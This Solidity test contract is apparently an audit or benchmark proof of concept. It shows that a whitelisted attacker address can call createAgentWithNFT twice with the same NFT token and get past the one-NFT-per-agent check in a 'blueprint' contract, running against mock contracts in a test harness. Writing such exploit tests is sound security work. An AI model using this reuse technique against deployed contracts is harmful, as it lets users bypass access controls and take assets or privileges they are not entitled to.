// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L06_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xBEEF);
    uint256 internal tokenId = 1;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, tokenId);
    }

    function _createAgentWithNFT(bytes32 pid, string memory prop, string memory url)
        private
        returns (bool ok)
    {
        vm.prank(attacker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid,
                prop,
                address(0),
                url,
                tokenId
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bool ok1 = _createAgentWithNFT(bytes32(uint256(1)), "prop1", "url1");
        assertTrue(ok1, "first createAgentWithNFT failed");
        assertTrue(blueprint.isWhitelistUser(attacker), "whitelist status should remain Issued");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)),
            "prop2",
            address(0),
            "url2",
            tokenId
        );

        vm.startPrank(attacker);
        bool ok2 = _bypass("whitelistedReusesSameNFT", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok2, "bypass failed: second createAgentWithNFT with same tokenId reverted");
    }
}
